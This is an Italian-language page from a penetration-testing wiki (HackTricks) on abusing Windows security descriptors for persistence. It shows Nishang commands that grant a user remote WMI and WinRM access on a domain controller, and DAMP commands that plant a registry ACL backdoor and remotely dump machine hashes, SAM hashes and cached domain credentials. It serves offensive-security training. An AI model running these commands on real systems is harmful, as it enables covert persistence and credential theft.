# <span class="translation-source-anchor" id="security-descriptors"></span>Descrittori di sicurezza

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="security-descriptors-1"></span>Descrittori di sicurezza

I descrittori di sicurezza di Windows contengono un SID del proprietario, un SID del gruppo primario, un ACL discrezionale (DACL) che controlla l'accesso e un ACL di sistema (SACL) usato principalmente per il controllo. Security Descriptor Definition Language (SDDL) è la rappresentazione testuale; una stringa ACE ha la forma `ace_type;ace_flags;rights;object_guid;inherit_object_guid;account_sid;`.<sup>[[1]](#references)[[4]](#references)</sup>

Un descrittore di sicurezza memorizza chi possiede un oggetto protetto e quali entità possono o non possono esercitare diritti specifici su di esso. Se un utente malintenzionato riesce a modificare una DACL, può concedere a un'entità con pochi privilegi diritti che normalmente richiedono un ruolo amministrativo.

Questo rende i descrittori modificati in modo mirato utili per la persistenza: l'account resta fuori dai gruppi privilegiati più evidenti, pur mantenendo l'accesso a una specifica interfaccia di gestione. Prima di eseguire i test, conserva il descrittore originale, così da poter annullare esattamente la modifica.

### <span class="translation-source-anchor" id="access-to-wmi"></span>Accesso a WMI

Puoi concedere a un utente l'accesso per **eseguire WMI da remoto** [**usando questo**](https://github.com/samratashok/nishang/blob/master/Backdoors/Set-RemoteWMI.ps1)<sup>[[2]](#references)</sup>:

```bash
Set-RemoteWMI -UserName student1 -ComputerName dcorp-dc -Namespace 'root\cimv2' -Verbose
Set-RemoteWMI -UserName student1 -ComputerName dcorp-dc -Namespace 'root\cimv2' -Remove -Verbose # Remove
```

### <span class="translation-source-anchor" id="access-to-winrm"></span>Accesso a WinRM

Concedi a un utente l'accesso a un endpoint PowerShell/WinRM remoto con la funzione `Set-RemotePSRemoting` di Nishang:<sup>[[2]](#references)</sup>

```bash
Set-RemotePSRemoting -UserName student1 -ComputerName <remotehost> -Verbose
Set-RemotePSRemoting -UserName student1 -ComputerName <remotehost> -Remove #Remove
```

### <span class="translation-source-anchor" id="remote-access-to-hashes"></span>Accesso remoto agli hash

DAMP può creare una backdoor basata sugli ACL del registro che in seguito consente il recupero remoto dell'hash dell'account computer, degli hash SAM locali e delle credenziali di dominio memorizzate nella cache. La concessione di questi diritti circoscritti a un account altrimenti ordinario, soprattutto su un controller di dominio, garantisce una potente persistenza senza richiedere l'appartenenza a gruppi privilegiati.<sup>[[3]](#references)</sup>

```bash
# allows for the remote retrieval of a system's machine and local account hashes, as well as its domain cached credentials.
Add-RemoteRegBackdoor -ComputerName <remotehost> -Trustee student1 -Verbose

# Abuses the ACL backdoor set by Add-RemoteRegBackdoor to remotely retrieve the local machine account hash for the specified machine.
Get-RemoteMachineAccountHash -ComputerName <remotehost> -Verbose

# Abuses the ACL backdoor set by Add-RemoteRegBackdoor to remotely retrieve the local SAM account hashes for the specified machine.
Get-RemoteLocalAccountHash -ComputerName <remotehost> -Verbose

# Abuses the ACL backdoor set by Add-RemoteRegBackdoor to remotely retrieve the domain cached credentials for the specified machine.
Get-RemoteCachedCredential -ComputerName <remotehost> -Verbose
```

Consulta [**Silver Ticket**](silver-ticket.md) per scoprire come usare l'hash dell'account computer di un controller di dominio.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Linguaggio di definizione del descrittore di sicurezza - Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/secauthz/security-descriptor-definition-language)
- [2] [nishang - Set-RemoteWMI.ps1](https://github.com/samratashok/nishang/blob/master/Backdoors/Set-RemoteWMI.ps1)
- [3] [DAMP - Progetto di modifica discrezionale delle ACL](https://github.com/HarmJ0y/DAMP)
- [4] [Microsoft Learn — Formato della stringa del descrittore di sicurezza](https://learn.microsoft.com/en-us/windows/win32/secauthz/security-descriptor-string-format)

{{#include ../../banners/hacktricks-training.md}}
